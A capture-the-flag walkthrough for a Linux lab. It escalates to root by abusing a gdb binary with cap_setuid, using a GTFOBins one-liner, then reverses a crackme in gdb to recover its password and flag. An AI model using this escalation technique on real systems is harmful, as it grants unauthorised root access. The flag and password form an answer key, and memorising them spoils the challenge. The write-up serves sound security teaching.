* **Difficulty**: Medium
* **Categories**: Capabilities
* **Description**: The user can escalate privileges due to a binary with misconfigured capabilities.
* **Author**: malwaredetective

After logging into the box, you’ll find a classic “crackme” binary challenge and a message in your home directory:

```bash
hacker@root-crawler-level-8:~$ ls -l
total 24
-rw-r--r-- 1 hacker hacker    76 Jun 22 20:00 challenge.txt
-rwxr-xr-x 1 hacker hacker 16464 Jun 22 20:00 crackme
lrwxrwxrwx 1 hacker hacker    12 Jun 22 20:00 gdb -> /usr/bin/gdb
```

```bash
hacker@root-crawler-level-8:~$ cat challenge.txt
Can you reverse engineer this classic 'crackme' challenge and get the flag?
```

Enumerating for binaries with unusual capabilities reveals extended permissions of `/usr/bin/gdb`. 

```bash
hacker@root-crawler-level-8:~$ getcap -r / 2>/dev/null
/usr/bin/gdb cap_setuid=ep
```

Cross-referencing this find with GTFOBins: https://gtfobins.github.io/gtfobins/gdb/#capabilities provides us with the following command to escalate our privileges: `./gdb -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit`.

```bash
hacker@root-crawler-level-8:~$ ./gdb -nx -ex 'python import os; os.setuid(0)' -ex '!sh' -ex quit
GNU gdb (Ubuntu 15.0.50.20240403-0ubuntu1) 15.0.50.20240403-git
Copyright (C) 2024 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
Type "show copying" and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuration details.
For bug reporting instructions, please see:
<https://www.gnu.org/software/gdb/bugs/>.
Find the GDB manual and other documentation resources online at:
    <http://www.gnu.org/software/gdb/documentation/>.

For help, type "help".
Type "apropos word" to search for commands related to "word".
# id
uid=0(root) gid=1001(hacker) groups=1001(hacker)
```

As a bonus challenge, lets try solving the "crackme" challenge binary. When executed, the binary asks the user to input a password. 

```bash
hacker@root-crawler-level-8:~$ ./crackme
Enter password: letmein123
Wrong password.
```

Let's open the binary with `gdb` and try setting a breakpoint on the `main` function.

```bash
hacker@root-crawler-level-8:~$ ./gdb crackme
GNU gdb (Ubuntu 15.0.50.20240403-0ubuntu1) 15.0.50.20240403-git
Copyright (C) 2024 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
Type "show copying" and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuration details.
For bug reporting instructions, please see:
<https://www.gnu.org/software/gdb/bugs/>.
Find the GDB manual and other documentation resources online at:
    <http://www.gnu.org/software/gdb/documentation/>.

For help, type "help".
Type "apropos word" to search for commands related to "word"...
Reading symbols from crackme...

This GDB supports auto-downloading debuginfo from the following URLs:
  <https://debuginfod.ubuntu.com>
Enable debuginfod for this session? (y or [n]) y
Debuginfod has been enabled.
To make this setting permanent, add 'set debuginfod enabled on' to .gdbinit.
Downloading separate debug info for /home/hacker/crackme
(No debugging symbols found in crackme)
```

```bash
(gdb) break main
Breakpoint 1 at 0x12c0
```

Now lets `run` the binary until we reach out breakpoint:

```bash
(gdb) run
Starting program: /home/hacker/crackme
warning: Error disabling address space randomization: Operation not permitted
warning: opening /proc/self/mem file failed: Permission denied (13)
Downloading separate debug info for system-supplied DSO at 0x7ffd9c7bf000
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Breakpoint 1, 0x000063d9738bd2c0 in main ()
```

Let's review the assembly instructions using `disas main`: 

```gdb
(gdb) disas main
Dump of assembler code for function main:
   0x000063d9738bd2b8 <+0>:     endbr64
   0x000063d9738bd2bc <+4>:     push   %rbp
   0x000063d9738bd2bd <+5>:     mov    %rsp,%rbp
=> 0x000063d9738bd2c0 <+8>:     sub    $0x70,%rsp
   0x000063d9738bd2c4 <+12>:    mov    %fs:0x28,%rax
   0x000063d9738bd2cd <+21>:    mov    %rax,-0x8(%rbp)
   0x000063d9738bd2d1 <+25>:    xor    %eax,%eax
   0x000063d9738bd2d3 <+27>:    movabs $0x30383220373031,%rax
   0x000063d9738bd2dd <+37>:    mov    %rax,-0x68(%rbp)
   0x000063d9738bd2e1 <+41>:    movl   $0x0,-0x6c(%rbp)
   0x000063d9738bd2e8 <+48>:    jmp    0x63d9738bd306 <main+78>
   0x000063d9738bd2ea <+50>:    mov    -0x6c(%rbp),%eax
   0x000063d9738bd2ed <+53>:    cltq
   0x000063d9738bd2ef <+55>:    movzbl -0x68(%rbp,%rax,1),%eax
   0x000063d9738bd2f4 <+60>:    xor    $0x55,%eax
   0x000063d9738bd2f7 <+63>:    mov    %eax,%edx
   0x000063d9738bd2f9 <+65>:    mov    -0x6c(%rbp),%eax
   0x000063d9738bd2fc <+68>:    cltq
   0x000063d9738bd2fe <+70>:    mov    %dl,-0x60(%rbp,%rax,1)
   0x000063d9738bd302 <+74>:    addl   $0x1,-0x6c(%rbp)
   0x000063d9738bd306 <+78>:    cmpl   $0x6,-0x6c(%rbp)
   0x000063d9738bd30a <+82>:    jle    0x63d9738bd2ea <main+50>
   0x000063d9738bd30c <+84>:    movb   $0x0,-0x59(%rbp)
   0x000063d9738bd310 <+88>:    lea    0xd19(%rip),%rax        # 0x63d9738be030
   0x000063d9738bd317 <+95>:    mov    %rax,%rdi
   0x000063d9738bd31a <+98>:    mov    $0x0,%eax
   0x000063d9738bd31f <+103>:   call   0x63d9738bd0d0 <printf@plt>
   0x000063d9738bd324 <+108>:   mov    0x2d25(%rip),%rax        # 0x63d9738c0050 <stdout@GLIBC_2.2.5>
   0x000063d9738bd32b <+115>:   mov    %rax,%rdi
   0x000063d9738bd32e <+118>:   call   0x63d9738bd110 <fflush@plt>
   0x000063d9738bd333 <+123>:   mov    0x2d26(%rip),%rdx        # 0x63d9738c0060 <stdin@GLIBC_2.2.5>
   0x000063d9738bd33a <+130>:   lea    -0x50(%rbp),%rax
   0x000063d9738bd33e <+134>:   mov    $0x40,%esi
   0x000063d9738bd343 <+139>:   mov    %rax,%rdi
   0x000063d9738bd346 <+142>:   call   0x63d9738bd0f0 <fgets@plt>
   0x000063d9738bd34b <+147>:   test   %rax,%rax
   0x000063d9738bd34e <+150>:   jne    0x63d9738bd366 <main+174>
   0x000063d9738bd350 <+152>:   lea    0xcea(%rip),%rax        # 0x63d9738be041
   0x000063d9738bd357 <+159>:   mov    %rax,%rdi
   0x000063d9738bd35a <+162>:   call   0x63d9738bd0b0 <puts@plt>
   0x000063d9738bd35f <+167>:   mov    $0x1,%eax
   0x000063d9738bd364 <+172>:   jmp    0x63d9738bd3b8 <main+256>
   0x000063d9738bd366 <+174>:   lea    -0x50(%rbp),%rax
   0x000063d9738bd36a <+178>:   lea    0xce5(%rip),%rdx        # 0x63d9738be056
   0x000063d9738bd371 <+185>:   mov    %rdx,%rsi
   0x000063d9738bd374 <+188>:   mov    %rax,%rdi
   0x000063d9738bd377 <+191>:   call   0x63d9738bd0e0 <strcspn@plt>
   0x000063d9738bd37c <+196>:   movb   $0x0,-0x50(%rbp,%rax,1)
   0x000063d9738bd381 <+201>:   lea    -0x60(%rbp),%rdx
   0x000063d9738bd385 <+205>:   lea    -0x50(%rbp),%rax
   0x000063d9738bd389 <+209>:   mov    %rdx,%rsi
   0x000063d9738bd38c <+212>:   mov    %rax,%rdi
   0x000063d9738bd38f <+215>:   call   0x63d9738bd100 <strcmp@plt>
   0x000063d9738bd394 <+220>:   test   %eax,%eax
   0x000063d9738bd396 <+222>:   jne    0x63d9738bd3a4 <main+236>
   0x000063d9738bd398 <+224>:   mov    $0x0,%eax
   0x000063d9738bd39d <+229>:   call   0x63d9738bd209 <print_flag>
   0x000063d9738bd3a2 <+234>:   jmp    0x63d9738bd3b3 <main+251>
   0x000063d9738bd3a4 <+236>:   lea    0xcad(%rip),%rax        # 0x63d9738be058
   0x000063d9738bd3ab <+243>:   mov    %rax,%rdi
   0x000063d9738bd3ae <+246>:   call   0x63d9738bd0b0 <puts@plt>
   0x000063d9738bd3b3 <+251>:   mov    $0x0,%eax
   0x000063d9738bd3b8 <+256>:   mov    -0x8(%rbp),%rdx
   0x000063d9738bd3bc <+260>:   sub    %fs:0x28,%rdx
   0x000063d9738bd3c5 <+269>:   je     0x63d9738bd3cc <main+276>
   0x000063d9738bd3c7 <+271>:   call   0x63d9738bd0c0 <__stack_chk_fail@plt>
   0x000063d9738bd3cc <+276>:   leave
   0x000063d9738bd3cd <+277>:   ret
```

Next, lets set a breakpoint at the address where the string compare: `strcmp` function is called. This is most likely when password is checked.

```bash
(gdb) break *0x56cfeb81b100
Breakpoint 2 at 0x56cfeb81b100
```

Now let's `continue` the execution of our program and input a password. If we configured our breakpoint successfully, we should get stopped at the call to the `strcmp` function. 

```bash
(gdb) continue
Continuing.
Enter password: letmein

Breakpoint 2, 0x000063d9738bd100 in strcmp@plt ()
```

Now lets enumerate the value of our registers to see if we can identity the password. 

```bash
(gdb) info registers
rax            0x7ffdd6619e60      140728200175200
rbx            0x7ffdd6619fd8      140728200175576
rcx            0x7                 7
rdx            0x7ffdd6619e50      140728200175184
rsi            0x7ffdd6619e50      140728200175184
rdi            0x7ffdd6619e60      140728200175200
rbp            0x7ffdd6619eb0      0x7ffdd6619eb0
rsp            0x7ffdd6619e38      0x7ffdd6619e38
r8             0x63d9980bc6b8      109786209961656
r9             0x410               1040
r10            0x1                 1
r11            0x246               582
r12            0x1                 1
r13            0x0                 0
r14            0x63d9738bfd90      109785597607312
r15            0x790b93908000      133090627321856
rip            0x63d9738bd100      0x63d9738bd100 <strcmp@plt>
eflags         0x202               [ IF ]
cs             0x33                51
ss             0x2b                43
ds             0x0                 0
es             0x0                 0
fs             0x0                 0
gs             0x0                 0
fs_base        0x790b936b5740      133090624886592
gs_base        0x0
```

In the assembly just before the call to string compare, the `%RAX` and `%RDX` registers were copied into other registers. We can convert the contents of a register to an ASCII string using `x/s 0x12345`.

```bash
   0x000063d9738bd389 <+209>:   mov    %rdx,%rsi
   0x000063d9738bd38c <+212>:   mov    %rax,%rdi
   0x000063d9738bd38f <+215>:   call   0x63d9738bd100 <strcmp@plt>
```

Analyzing the value of `%RAX` and `%RDX` reveals the invalid password we submitted is being compared to the string `debugme`.

```bash
(gdb) x/s 0x7ffdd6619e60
0x7ffdd6619e60: "letmein"
(gdb) x/s 0x7ffdd6619e50
0x7ffdd6619e50: "debugme"
```

Restarting the application and inputting a valid password will print the flag. 

```bash
hacker@root-crawler-level-8:~$ ./crackme
Enter password: debugme
Congratulations! Here is your flag:
flag{GBD_me_crazy_with_those_skills}
```






